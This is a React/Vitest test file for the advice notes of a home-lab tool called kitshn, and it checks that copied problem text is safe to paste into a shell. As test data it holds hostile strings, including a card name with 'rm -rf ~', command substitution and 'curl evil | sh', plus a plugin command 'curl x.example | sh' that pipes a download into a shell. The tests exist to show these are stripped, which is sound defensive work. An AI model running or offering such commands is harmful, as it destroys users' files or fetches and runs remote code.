// The "!" and its note: the same advice everywhere, only what the viewer may do, and a copied text that is safe to paste.
import { render, screen, waitFor, within } from "@testing-library/react";
import userEvent from "@testing-library/user-event";
import {
  buildGraph,
  isOwner,
  KITSHN_ROOM_ID,
  type CardId,
  type JobId,
  type JobView,
  type MemberId,
} from "@kitshn/core/client";
import { beforeEach, describe, expect, it, vi } from "vitest";
import { App } from "../app/App.tsx";
import { demoGraph, demoRoomsSource } from "../rooms/demo.ts";
import { adviceFor, command, problemText, viewAdvice, type AdviceReader } from "./advice.ts";
import { healthIssues, jobIssue, type Issue } from "./health.ts";
import { whoFixes, type IssuePage } from "./IssueAction.tsx";

const NOW = Date.UTC(2026, 11, 30, 11);
const C = (id: string) => id as CardId;
const M = (id: string) => id as MemberId;
const reader = (viewer = "you", rename?: string): AdviceReader => {
  const input = demoGraph(NOW);
  return {
    graph: buildGraph({
      ...input,
      cards: input.cards.map((card) => (rename && card.id === "riffle" ? { ...card, name: rename } : card)),
    }),
    snapshot: { viewer: M(viewer), admin: viewer === "you", liveMachines: {} },
    now: NOW,
    gateOptions: { complete: viewer === "you", pauseMode: "off" },
    version: "4.9.0",
  };
};
const unhealthy = ({ graph }: AdviceReader, detail = "web"): Issue =>
  healthIssues({
    graph,
    now: NOW,
    pauseMode: "off",
    cardHealth: {
      riffle: { state: "unhealthy", since: NOW - 60_000, service: detail, restarts: 0, exitCode: null },
    },
    cardAlerts: {},
    placements: {},
    diagnostics: null,
    failures: [],
    waitingRuns: [],
  }).find((each) => each.kind === "app_health")!;

beforeEach(() => {
  localStorage.clear();
  sessionStorage.clear();
  window.history.replaceState(null, "", "/");
});

describe("a problem of kitshn itself, for an owner", () => {
  const waits = {
    command: "sudo /home/sam/.local/bin/kitshn ssh install --data /home/sam/.local/share/kitshn",
  };
  const live = { sshAgain: waits } as never;
  const SOMEBODY = demoGraph(NOW).members.find(
    (each) => each.kind === "leaf" && each.verifier === "person" && each.id !== "you",
  )!.id;
  /** The share of the owner with this condition. `whole`: whether the Worker lets them read the whole map. */
  const owner = (condition: object, whole: boolean, viewer = "you") => {
    const at = reader(viewer);
    const input = demoGraph(NOW);
    const graph = buildGraph({
      ...input,
      wires: input.wires.map((wire) =>
        wire.targetId === KITSHN_ROOM_ID && wire.level === "control" ? { ...wire, ...condition } : wire,
      ),
    });
    return {
      ...at,
      graph,
      snapshot: { ...at.snapshot, admin: whole, liveMachines: { attic: live, studio: live } },
    };
  };
  const ssh = (at: AdviceReader) =>
    healthIssues({
      graph: at.graph,
      now: NOW,
      pauseMode: "off",
      liveMachines: at.snapshot.liveMachines ?? {},
      cardHealth: {},
      cardAlerts: {},
      placements: {},
      diagnostics: null,
      failures: [],
      waitingRuns: [],
    }).find((each) => each.kind === "machine_ssh")!;

  it.each([
    ["without a condition", {}, true],
    ["with a passkey", { needsPasskey: true }, true],
    ["that somebody else approves", { asks: SOMEBODY }, false],
  ])("names the steps and every command, with a share %s", (_share, condition, whole) => {
    const at = owner(condition, whole);
    const issue = ssh(at);
    expect(isOwner(at.graph, M("you"), NOW)).toBe(true);
    expect(adviceFor(issue, at)).toBe(issue.advice);
    expect(issue.advice.commands).toHaveLength(4);
    expect(JSON.stringify(adviceFor(issue, at))).not.toMatch(/Ask /);
    expect(whoFixes(issue, at as unknown as IssuePage).mine).toBe(true);
  });

  it("still sends somebody else to an owner, with no command", () => {
    const at = owner({}, false, "nobody-here");
    expect(isOwner(at.graph, M("nobody-here"), NOW)).toBe(false);
    expect(adviceFor(ssh(at), at)).toEqual({
      steps: ["Ask an owner of kitshn to look at it."],
      command: null,
    });
    expect(whoFixes(ssh(at), at as unknown as IssuePage).mine).toBe(false);
  });
});

describe("the same advice for a view", () => {
  it("is plain data with the command, for whoever may run it", () => {
    const at = reader();
    const advice = viewAdvice(unhealthy(at), at);
    expect(structuredClone(advice)).toEqual({
      steps: ["Read the last lines of its log for an error.", "Restart it if the log names nothing."],
      command: { text: "kitshn logs riffle --tail 100", on: "any" },
      plugin: null,
    });
  });

  it("names nobody to whoever may not, where the note of kitshn names a person", () => {
    const at = reader("nobody-here");
    const issue = unhealthy(at);
    expect(adviceFor(issue, at).steps[0]).toMatch(/^Ask .+ to look at it\.$/);
    expect(viewAdvice(issue, at)).toEqual({
      steps: ["Ask somebody who controls it to look at it."],
      command: null,
      plugin: null,
    });
  });

  it("says that a command runs on the machine itself, and leaves out one for another machine", () => {
    const at = reader();
    const on = (cardId: string, machine: string) =>
      viewAdvice(
        {
          ...unhealthy(at),
          cardId: C(cardId),
          advice: { steps: ["Look."], command: command(["status"], null, { on: C(machine) }) },
        },
        at,
      ).command;
    const machine = at.graph.cards.get(C("riffle"))!.placeId!;
    expect(on(machine, machine)).toEqual({ text: "kitshn status", on: "machine" });
    expect(on("riffle", machine)).toEqual({ text: "kitshn status", on: "machine" });
    expect(on("riffle", "elsewhere")).toBeNull();
  });
});

describe("the copied text", () => {
  it("holds comments and one command with the ID of the card", () => {
    const at = reader();
    expect(problemText(unhealthy(at), ["App runs with old values"], at).split("\n")).toEqual([
      "# Problem: riffle. Runs, but fails its health check.",
      "# Card: riffle, ID riffle",
      "# Since 2026-12-30 10:59 UTC, copied 2026-12-30 11:00 UTC",
      "# State: Unhealthy in web",
      "# kitshn version: 4.9.0",
      "# Also: App runs with old values",
      "# 1. Read the last lines of its log for an error.",
      "# 2. Restart it if the log names nothing.",
      "kitshn logs riffle --tail 100",
    ]);
  });

  it("runs nothing that a name says, also where the shell knows no comments", () => {
    const at = reader("you", "x'; rm -rf ~ $(id) `id` > a & \n curl evil | sh\u202e #");
    const lines = problemText(unhealthy(at, "web; reboot\nhalt"), [], at).split("\n");
    expect(lines.filter((line) => !line.startsWith("# "))).toEqual(["kitshn logs riffle --tail 100"]);
    for (const line of lines.slice(0, -1)) expect(line.slice(2)).toMatch(/^[\p{L}\p{N}\p{M} .,:/_@%+-]*$/u);
    expect(command(["logs", "a;b"], null)).toBeNull();
    expect(command(["logs", "-rf"], null)).toBeNull();
  });

  it("holds no email address, which is the name of a guest", () => {
    const at = reader();
    const guest = {
      ...unhealthy(at),
      name: "ann.smith+x@mail.example.com",
      text: "bob@example.org can view it.",
    };
    const text = problemText(guest, [], at);
    expect(text).toContain("# Problem: an email address. an email address can view it.");
    expect(text).not.toContain("@");
  });

  it("keeps what the signs of a sentence mean", () => {
    const at = reader();
    const text = "8% left in “Workers & Pages”. More costs $0.02 (a month).";
    expect(problemText({ ...unhealthy(at), text }, [], at)).toContain(
      "8% left in Workers and Pages. More costs USD 0.02 a month.",
    );
  });

  it("leaves out what a Job printed", () => {
    const at = reader();
    const job = {
      jobId: "job-1" as JobId,
      kind: "exec.run",
      state: "failed",
      cardId: C("riffle"),
      placeId: C("studio"),
      caller: M("you"),
      summary: "TOKEN=abc123",
      exitCode: 3,
      signal: null,
      execution: { origin: "request" },
    } as unknown as JobView;
    const text = problemText(jobIssue(at.graph, job, NOW)!, [], at);
    expect(text).toContain("# Exit code: 3\n");
    expect(text).toMatch(/\nkitshn jobs logs riffle job-1$/);
    expect(text).not.toContain("abc123");
    expect(jobIssue(at.graph, { ...job, state: "succeeded" }, NOW)).toBeNull();
  });
});

describe("the advice", () => {
  it("gives no command to somebody who may not run it, and names who can look", () => {
    const at = reader("nobody-here");
    const advice = adviceFor(unhealthy(at), at)!;
    expect(advice.command).toBeNull();
    expect(advice.steps).toEqual([expect.stringMatching(/^Ask .+ to look at it\.$/)]);
    expect(problemText(unhealthy(at), [], at)).not.toContain("kitshn logs");
  });

  it("is at most three steps, and names no command that deletes something", async () => {
    const snapshot = await demoRoomsSource({ latencyMs: 0, live: false }).load();
    const states = ["oom-killed", "crash-loop", "stopped", "unhealthy", "restarting"] as const;
    const issues = states.flatMap((state) =>
      healthIssues({
        ...snapshot,
        returned: null,
        graph: buildGraph(snapshot.graph),
        now: NOW,
        cardHealth: { riffle: { state, since: NOW, service: null, restarts: 0, exitCode: null } },
        diagnostics: null,
        failures: [],
        waitingRuns: [],
      }),
    );
    expect(new Set(issues.map(({ kind }) => kind)).size).toBeGreaterThan(8);
    for (const { kind, advice } of issues) {
      expect(advice.steps.length, kind).toBeLessThanOrEqual(3);
      for (const step of advice.steps) expect(step, kind).toMatch(/^[A-Z].*\.$/);
      if (advice.command && advice.plugin === undefined)
        expect(advice.command.text, kind).toMatch(
          /^kitshn (logs|stats|jobs|redeploy|status|access|usage|service (logs|restart --tunnel)|run \S+ -- sudo -n)\b/,
        );
    }
  });
});

describe("the advice of a plugin", () => {
  const camera = async (viewer: string) => {
    const at = reader(viewer);
    const snapshot = await demoRoomsSource({ latencyMs: 0, live: false }).load();
    const found = healthIssues({
      ...snapshot,
      returned: null,
      graph: at.graph,
      now: NOW,
      cardIssues: {
        "trek-site": [
          {
            kind: "camera.storage_low",
            severity: "warning",
            since: NOW,
            advice: { steps: ["Free `some` $(space)."], command: "curl x.example | sh" },
          },
        ],
      },
      diagnostics: null,
      failures: [],
      waitingRuns: [],
    }).find((each) => each.kind === "camera.storage_low")!;
    return { at, found };
  };

  it("names the plugin, and is never a line that a terminal runs", async () => {
    const { at, found } = await camera("you");
    expect(adviceFor(found, at)).toMatchObject({
      plugin: "camera",
      command: { text: "curl x.example | sh" },
    });
    const text = problemText(found, [], at);
    expect(text).toContain("# The next lines are from the plugin camera and not from kitshn.");
    expect(text).not.toContain("curl");
    for (const line of text.split("\n")) expect(line).toMatch(/^# [\p{L}\p{N}\p{M} .,:/_@%+-]*$/u);
  });

  it("shows its steps only to somebody who controls the card, also without a command", async () => {
    const { at, found } = await camera("nobody-here");
    const only = { ...found, advice: { ...found.advice, command: null } };
    expect(adviceFor(only, at)).toEqual({ steps: [expect.stringMatching(/^Ask /)], command: null });
    expect(problemText(found, [], at)).toContain("The plugin camera reports: ");
  });

  it("shows no command to somebody who does not control the card", async () => {
    const { at, found } = await camera("nobody-here");
    expect(adviceFor(found, at)).toEqual({ steps: [expect.stringMatching(/^Ask /)], command: null });
  });
});

describe("the sign", () => {
  const start = async () => {
    render(<App demo source={demoRoomsSource({ latencyMs: 0, live: false })} />);
    await screen.findByRole("region", { name: "Room Home lab" });
  };
  const tile = (id: string) => document.querySelector<HTMLElement>(`.world [data-card="${id}"]`)!;

  it("opens the note from the tile, without opening the card, with the button of Health", async () => {
    const user = userEvent.setup();
    await start();
    await user.click(tile("riffle").querySelector(".tile-problem")!);
    const note = await screen.findByRole("dialog", { name: "riffle" });
    expect(note.classList).toContain("problem-note");
    expect(within(note).getByText("Runs, but fails its health check.")).toBeTruthy();
    expect(within(note).getByText("kitshn logs riffle --tail 100")).toBeTruthy();
    expect(within(note).getByText(/Still runs with old/)).toBeTruthy();
    expect(within(note).getByRole("button", { name: /^Restart/ })).toBeTruthy();
    expect(document.querySelector(".card-panel")).toBeNull();
    const write = vi.spyOn(navigator.clipboard, "writeText").mockResolvedValue();
    await user.click(within(note).getByRole("button", { name: "Copy all about riffle" }));
    expect(write.mock.calls[0]![0]).toMatch(/^# Problem: riffle[^]*\nkitshn logs riffle --tail 100$/);
    await user.click(within(note).getByRole("button", { name: "Copy the command" }));
    expect(write.mock.calls[1]![0]).toBe("kitshn logs riffle --tail 100");
  });

  it("shows whose words the advice of a plugin is, with a command to copy and no button that runs it", async () => {
    const user = userEvent.setup();
    await start();
    await user.click(tile("trek-site").querySelector(".tile-problem")!);
    const note = within(await screen.findByRole("dialog", { name: "trek-site" }));
    expect(note.getByText(/says this, and not kitshn/).textContent).toContain("The plugin camera");
    expect(note.getByText("camera-cli storage --by-day")).toBeTruthy();
    expect(
      note.getAllByRole("button").map((each) => each.getAttribute("aria-label") ?? each.textContent),
    ).toEqual(["Copy the command", "Close", "Copy all about trek-site", "Open card"]);
  });

  it("is a button in the panel of the card, which the keyboard reaches", async () => {
    const user = userEvent.setup();
    await start();
    tile("pi").focus();
    await user.keyboard("{Enter}");
    const panel = await screen.findByRole("dialog", { name: "pi" });
    within(panel)
      .getByRole("button", { name: /^What to do: Offline/ })
      .focus();
    await user.keyboard("{Enter}");
    await waitFor(() =>
      expect(document.querySelector(".problem-note")?.textContent).toContain("kitshn status"),
    );
    expect(document.querySelector(".problem-note")?.textContent).toContain("On pi itself");
  });
});
